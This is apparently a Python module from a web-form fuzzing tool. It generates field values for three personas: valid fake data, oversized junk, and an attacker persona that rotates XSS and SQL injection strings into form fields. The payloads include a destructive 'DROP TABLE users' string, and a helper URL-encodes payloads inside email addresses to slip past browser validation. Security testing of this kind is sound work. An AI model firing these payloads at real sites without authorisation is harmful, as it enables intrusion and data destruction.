"""
payload_generator.py — Payload Generator

Generates a concrete dictionary of field → value mappings for a form,
driven entirely by the persona assigned by persona_engine.py.

Three generation strategies:

  impatient_user  — Realistic, valid-looking data produced by Faker.
                    Fast to type, plausible, passes basic validation.

  copy_paster     — Oversized strings, encoded garbage, and special
                    characters designed to break length / encoding assumptions.

  attacker        — OWASP-grade XSS and SQL injection payloads rotated
                    across fields to maximise injection surface coverage.

Usage:
    from form_detector   import detect_forms
    from form_analyzer   import analyze_form
    from persona_engine  import decide_persona
    from payload_generator import generate_payloads

    for raw in detect_forms("https://example.com/login"):
        form     = decide_persona(analyze_form(raw))
        payloads = generate_payloads(form)
        print(payloads)
        # {"#email": "alice@example.org", "#password": "' OR '1'='1", ...}
"""

from __future__ import annotations

from faker import Faker


# ---------------------------------------------------------------------------
# Faker instance — fixed seed for deterministic output
# ---------------------------------------------------------------------------

_faker = Faker()
Faker.seed(42)


# ---------------------------------------------------------------------------
# Payload libraries
# ---------------------------------------------------------------------------

# --- attacker: XSS payloads -------------------------------------------------
XSS_PAYLOADS: list[str] = [
    "<script>alert('xss')</script>",
    '"><img src=x onerror=alert(1)>',
    "<svg onload=alert(document.domain)>",
    "javascript:alert(document.cookie)",
    "<body onload=alert('XSS')>",
    "';alert('xss');//",
    '<iframe src="javascript:alert(\'xss\')"></iframe>',
    "<<SCRIPT>alert('XSS');//<</SCRIPT>",
    "<INPUT TYPE=\"IMAGE\" SRC=\"javascript:alert('XSS');\">",
    "';!--\"<XSS>=&{()}",
]

# --- attacker: SQL injection payloads ---------------------------------------
SQL_PAYLOADS: list[str] = [
    "' OR '1'='1",
    "' OR '1'='1' --",
    "' OR 1=1--",
    "admin'--",
    "' UNION SELECT null, null--",
    "1; DROP TABLE users--",
    "' AND 1=0 UNION ALL SELECT 'admin','81dc9bdb52d04dc20036dbd8313ed055",
    "' OR 'unusual'='unusual'",
    "') OR ('1'='1",
    "1' ORDER BY 1--+",
]

# --- copy_paster: oversized / special-character strings ---------------------
COPY_PASTER_PAYLOADS: list[str] = [
    # Pure length stress (500 chars)
    "A" * 500,
    # Mixed unicode + length stress (2 000 chars)
    ("ñ中文العربية😀" * 200)[:2_000],
    # Special / shell characters
    "!@#$%^&*()_+-=[]{}|;':\",./<>?\\`~" * 10,
    # Whitespace abuse
    "   \t\n\r   " * 50,
    # URL-encoded garbage
    "%27%20OR%20%271%27%3D%271%27%3B%00" * 20,
    # HTML entities
    "&lt;script&gt;alert(1)&lt;/script&gt;" * 15,
    # Null bytes
    "\x00" * 200,
    # Long repeated email-shaped string
    ("user" * 125) + "@" + ("domain" * 40) + ".com",
]


# ---------------------------------------------------------------------------
# Per-classification value factories for impatient_user
# ---------------------------------------------------------------------------

import urllib.parse

def _gmail_value(payload: str = "", encode: bool = True) -> str:
    """
    Generate a realistic Gmail address, optionally with a payload in the 'plus' part.
    
    Args:
        payload: The security payload to inject.
        encode: Whether to URL-encode the payload to bypass browser validation.
    """
    first_name = _faker.first_name().lower().replace(" ", "")
    last_name  = _faker.last_name().lower().replace(" ", "")
    number     = _faker.random_int(min=10, max=9999)
    
    if payload:
        # Clean the payload to be more likely to pass email validation
        # Many validators reject spaces and certain special characters even in the plus part.
        # We'll URL-encode it by default to bypass strict browser-side checks for characters like '<'.
        if encode:
            clean_payload = urllib.parse.quote(payload)
        else:
            clean_payload = payload.replace(" ", "")
            
        return f"{first_name}.{last_name}.{number}+{clean_payload}@gmail.com"
        
    return f"{first_name}.{last_name}.{number}@gmail.com"


def _fake_value_for(classification: str) -> str:
    """
    Return a realistic Faker-generated value for a given field classification.

    Args:
        classification: One of the labels produced by form_analyzer
                        ("email", "password", "text", "textarea", "number").

    Returns:
        A plausible string value appropriate for that field type.
    """
    mapping = {
        "email":    _gmail_value,
        "password": lambda: _faker.password(
            length=12,
            special_chars=True,
            digits=True,
            upper_case=True,
        ),
        "number":   lambda: str(_faker.random_int(min=1, max=9_999)),
        "textarea": lambda: _faker.paragraph(nb_sentences=3),
        "checkbox": lambda: "checked" if _faker.boolean() else "",
        "radio":    lambda: "checked",
        # Default — covers "text" and any unrecognised classification
        "text":     lambda: _faker.name(),
    }
    factory = mapping.get(classification, mapping["text"])
    return factory()


# ---------------------------------------------------------------------------
# Payload selectors — rotate through the payload lists by field index
# ---------------------------------------------------------------------------

def _attacker_value(field_index: int, classification: str) -> str:
    """
    Choose an attacker payload for one field.

    Strategy:
    - password fields always get a SQL injection payload (most impactful).
    - email fields always get an XSS payload.
    - Other fields alternate between XSS and SQL based on even/odd index.

    Args:
        field_index:    0-based position of the field in the form.
        classification: Semantic type of the field.

    Returns:
        One attacker payload string.
    """
    if classification in ("checkbox", "radio"):
        return "checked"

    if classification == "password":
        return SQL_PAYLOADS[field_index % len(SQL_PAYLOADS)]

    if classification == "email":
        # To ensure the test continues while still testing for vulnerabilities,
        # we embed the payload in the 'plus' part of a valid Gmail address.
        # We use URL encoding to bypass strict browser-side validation of '<' and '>'.
        payload = XSS_PAYLOADS[field_index % len(XSS_PAYLOADS)]
        return _gmail_value(payload, encode=True)

    # Alternate between the two payload types for variety
    if field_index % 2 == 0:
        return XSS_PAYLOADS[field_index % len(XSS_PAYLOADS)]
    return SQL_PAYLOADS[field_index % len(SQL_PAYLOADS)]


def _copy_paster_value(field_index: int, classification: str = "text") -> str:
    """
    Pick an oversized / special-character payload by rotating through the list.

    Args:
        field_index: 0-based position of the field in the form.
        classification: Semantic type of the field.

    Returns:
        One copy_paster payload string.
    """
    if classification in ("checkbox", "radio"):
        return "checked"

    if classification == "email":
        # Even for copy_paster, we use a valid Gmail format to pass validation,
        # but we still include the oversized payload in the 'plus' part.
        # We use URL encoding to bypass strict browser-side validation.
        payload = COPY_PASTER_PAYLOADS[field_index % len(COPY_PASTER_PAYLOADS)]
        return _gmail_value(payload, encode=True)

    return COPY_PASTER_PAYLOADS[field_index % len(COPY_PASTER_PAYLOADS)]


# ---------------------------------------------------------------------------
# Public API
# ---------------------------------------------------------------------------

def generate_payloads(form: dict) -> dict:
    """
    Generate a field-selector → value mapping for every field in *form*.

    The generation strategy is determined by ``form["persona"]["name"]``:

    - ``"attacker"``       → XSS / SQL injection payloads.
    - ``"copy_paster"``    → Oversized and specially encoded strings.
    - ``"impatient_user"`` → Realistic Faker-generated valid data.

    Args:
        form: An enriched form dict containing at minimum:
              ``form["persona"]["name"]`` (str) and
              ``form["fields"]`` (list of dicts with ``"selector"`` and
              ``"classification"`` keys), as produced by the pipeline:
              detect_forms → analyze_form → decide_persona.

    Returns:
        Dict mapping each field's CSS selector to its generated value.
        Example::

            {
                "#email":    "alice@example.org",
                "#password": "' OR '1'='1",
                "input[name='csrf']": "<script>alert(1)</script>",
            }
    """
    persona_name = form.get("persona", {}).get("name", "impatient_user")
    fields       = form.get("fields", [])

    strategy = _STRATEGIES.get(persona_name, _strategy_impatient)
    return strategy(fields)


def generate_all_payloads(form: dict) -> list[dict]:
    """
    Generate ALL available payloads as individual test cases.

    Instead of picking one payload per field, this function produces one
    test case per payload index — each test case applies the N-th payload
    from the persona's list to EVERY field simultaneously.

    This lets the agent run multiple submissions, one per payload, so
    every payload in the library is exercised against the form.

    Args:
        form: Enriched form dict (with persona) from decide_persona().

    Returns:
        List of payload dicts, one per test round.
        Each dict maps selector → value, same shape as generate_payloads().
        Also includes a ``"_meta"`` key with round info::

            [
                {
                    "#email":    "<script>alert('xss')</script>",
                    "#password": "' OR '1'='1",
                    "_meta": {"round": 1, "total_rounds": 10, "label": "XSS round 1"}
                },
                ...
            ]
    """
    persona_name = form.get("persona", {}).get("name", "impatient_user")
    fields       = form.get("fields", [])

    all_cases = _ALL_PAYLOADS_STRATEGIES.get(persona_name, _all_impatient)(fields)
    return all_cases


# Single constant to control rounds across all personas — edit here to change
MAX_ROUNDS: int = 5


def _all_attacker(fields: list[dict]) -> list[dict]:
    """
    Exactly MAX_ROUNDS total rounds for attacker.
    Split evenly: first half XSS payloads, second half SQL payloads.
    Total is always MAX_ROUNDS regardless of payload list sizes.
    """
    cases: list[dict] = []

    xss_count = MAX_ROUNDS // 2          # e.g. 5 // 2 = 2
    sql_count = MAX_ROUNDS - xss_count   # e.g. 5 - 2 = 3
    total     = MAX_ROUNDS

    for i in range(xss_count):
        xss  = XSS_PAYLOADS[i % len(XSS_PAYLOADS)]
        case: dict[str, str] = {}
        for field in fields:
            selector       = field.get("selector", "")
            classification = field.get("classification", "text")
            if classification in ("checkbox", "radio"):
                case[selector] = "checked"
            elif classification == "password":
                case[selector] = SQL_PAYLOADS[i % len(SQL_PAYLOADS)]
            elif classification == "email":
                # Use URL encoding for the email field to bypass browser validation
                case[selector] = _gmail_value(xss, encode=True)
            else:
                case[selector] = xss
        case["_meta"] = {
            "round":        i + 1,
            "total_rounds": total,
            "label":        f"XSS payload {i + 1}/{xss_count}: {xss[:40]}",
            "payload_type": "xss",
        }
        cases.append(case)

    for i in range(sql_count):
        sql  = SQL_PAYLOADS[i % len(SQL_PAYLOADS)]
        case = {}
        for field in fields:
            selector       = field.get("selector", "")
            classification = field.get("classification", "text")
            if classification in ("checkbox", "radio"):
                case[selector] = "checked"
            elif classification == "email":
                # Use URL encoding for the email field to bypass browser validation
                case[selector] = _gmail_value(sql, encode=True)
            else:
                case[selector] = sql
        case["_meta"] = {
            "round":        xss_count + i + 1,
            "total_rounds": total,
            "label":        f"SQL payload {i + 1}/{sql_count}: {sql[:40]}",
            "payload_type": "sql",
        }
        cases.append(case)

    return cases


def _all_copy_paster(fields: list[dict]) -> list[dict]:
    """Capped at MAX_ROUNDS copy-paste payloads."""
    cases: list[dict] = []
    sample = COPY_PASTER_PAYLOADS[:MAX_ROUNDS]
    for i, payload in enumerate(sample):
        case: dict[str, str] = {}
        for field in fields:
            selector       = field.get("selector", "")
            classification = field.get("classification", "text")
            if classification in ("checkbox", "radio"):
                case[selector] = "checked"
            elif classification == "email":
                # Use URL encoding for the email field to bypass browser validation
                case[selector] = _gmail_value(payload, encode=True)
            else:
                case[selector] = payload
        preview = payload[:40].replace("\n", " ").replace("\t", " ")
        case["_meta"] = {
            "round":        i + 1,
            "total_rounds": len(sample),
            "label":        f"Copy-paste payload {i + 1}/{len(sample)}: {preview}...",
        }
        cases.append(case)
    return cases


def _all_impatient(fields: list[dict]) -> list[dict]:
    """MAX_ROUNDS rounds of fresh Faker-generated valid data."""
    cases: list[dict] = []
    for round_num in range(1, MAX_ROUNDS + 1):
        case: dict[str, str] = {}
        for field in fields:
            selector       = field.get("selector", "")
            classification = field.get("classification", "text")
            case[selector] = _fake_value_for(classification)
        case["_meta"] = {
            "round":        round_num,
            "total_rounds": MAX_ROUNDS,
            "label":        f"Valid data round {round_num}/{MAX_ROUNDS}",
        }
        cases.append(case)
    return cases



# ---------------------------------------------------------------------------
# Multi-round dispatch table
# ---------------------------------------------------------------------------

_ALL_PAYLOADS_STRATEGIES: dict[str, callable] = {
    "attacker":       _all_attacker,
    "copy_paster":    _all_copy_paster,
    "impatient_user": _all_impatient,
}


# ---------------------------------------------------------------------------
# Strategy functions — one per persona
# ---------------------------------------------------------------------------

def _strategy_attacker(fields: list[dict]) -> dict:
    """
    Generate OWASP-grade XSS and SQL injection payloads.

    Each field receives a payload chosen by type and index so that the full
    payload library is exercised across a multi-field form.

    Args:
        fields: Classified field dicts from the analyzed form.

    Returns:
        Selector → attacker payload string.
    """
    result: dict[str, str] = {}

    for index, field in enumerate(fields):
        selector       = field.get("selector", f"field_{index}")
        classification = field.get("classification", "text")
        result[selector] = _attacker_value(index, classification)

    return result


def _strategy_copy_paster(fields: list[dict]) -> dict:
    """
    Generate oversized strings and encoded / special-character inputs.

    Args:
        fields: Classified field dicts from the analyzed form.

    Returns:
        Selector → oversized payload string.
    """
    result: dict[str, str] = {}

    for index, field in enumerate(fields):
        selector         = field.get("selector", f"field_{index}")
        classification   = field.get("classification", "text")
        result[selector] = _copy_paster_value(index, classification)

    return result


def _strategy_impatient(fields: list[dict]) -> dict:
    """
    Generate realistic, valid-looking data using Faker.

    Each field's classification drives which Faker factory is called so that
    the data is plausible (e.g. an email field gets a real-looking email).

    Args:
        fields: Classified field dicts from the analyzed form.

    Returns:
        Selector → Faker-generated string.
    """
    result: dict[str, str] = {}

    for index, field in enumerate(fields):
        selector       = field.get("selector", f"field_{index}")
        classification = field.get("classification", "text")
        result[selector] = _fake_value_for(classification)

    return result


# ---------------------------------------------------------------------------
# Strategy dispatch table — extend here to add new personas
# ---------------------------------------------------------------------------

_STRATEGIES: dict[str, callable] = {
    "attacker":       _strategy_attacker,
    "copy_paster":    _strategy_copy_paster,
    "impatient_user": _strategy_impatient,
}


# ---------------------------------------------------------------------------
# CLI convenience
# ---------------------------------------------------------------------------

if __name__ == "__main__":
    import sys
    import json

    from form_detector  import detect_forms   # noqa: PLC0415
    from form_analyzer  import analyze_form   # noqa: PLC0415
    from persona_engine import decide_persona  # noqa: PLC0415

    target = sys.argv[1] if len(sys.argv) > 1 else "https://example.com"
    print(f"\nGenerating payloads for: {target}\n")

    for raw in detect_forms(target):
        form     = decide_persona(analyze_form(raw))
        payloads = generate_payloads(form)

        print(f"Form {form['form_index']} — type: {form['form_type']} "
              f"— persona: {form['persona']['name']}")
        print(json.dumps(payloads, indent=2, ensure_ascii=False))
        print("-" * 60)